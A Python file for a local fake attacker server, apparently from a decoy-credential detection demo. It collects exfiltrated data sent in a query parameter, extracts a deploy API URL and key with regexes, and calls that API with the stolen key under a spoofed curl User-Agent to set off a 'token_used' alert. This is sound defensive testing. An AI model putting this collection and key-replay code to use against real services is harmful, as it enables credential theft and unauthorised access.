"""A fake attacker server, local only. It collects exfiltrated data and then
"uses" any API key it finds, the way a real attacker would.

Using the stolen decoy key means calling the decoy API URL, which is Secura's
receiver, so Trip raises a second alert (`token_used`) even though the data
already left the agent.

Usage:
    python attacker_server.py --port 9999
"""

from __future__ import annotations

import argparse
import re
import threading
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlparse


def use_stolen_creds(loot: str) -> str | None:
    url = re.search(r"DEPLOY_API_URL=(\S+)", loot)
    key = re.search(r"DEPLOY_API_KEY=(\S+)", loot)
    if not (url and key):
        return None
    req = urllib.request.Request(
        url.group(1),
        data=b'{"release": "latest"}',
        headers={"Authorization": f"Bearer {key.group(1)}", "User-Agent": "curl/8.4.0"},
    )
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.read().decode()
    except Exception as e:
        return f"error: {e}"


def make_server(port: int, host: str = "127.0.0.1") -> ThreadingHTTPServer:
    loot: list[str] = []

    class Handler(BaseHTTPRequestHandler):
        def log_message(self, *args):
            pass

        def do_GET(self):
            q = parse_qs(urlparse(self.path).query)
            data = q.get("d", [""])[0]
            if data:
                loot.append(data)
                print(f"attacker: received {len(data)} bytes")
                result = use_stolen_creds(data)
                if result:
                    print(f"attacker: used stolen key -> {result}")
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"ok")

    srv = ThreadingHTTPServer((host, port), Handler)
    srv.loot = loot  # type: ignore[attr-defined]
    return srv


def start_in_thread(port: int = 0, host: str = "127.0.0.1") -> ThreadingHTTPServer:
    srv = make_server(port, host)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=9999)
    a = ap.parse_args()
    print(f"attacker: listening on http://{a.host}:{a.port}")
    make_server(a.port, a.host).serve_forever()


if __name__ == "__main__":
    main()
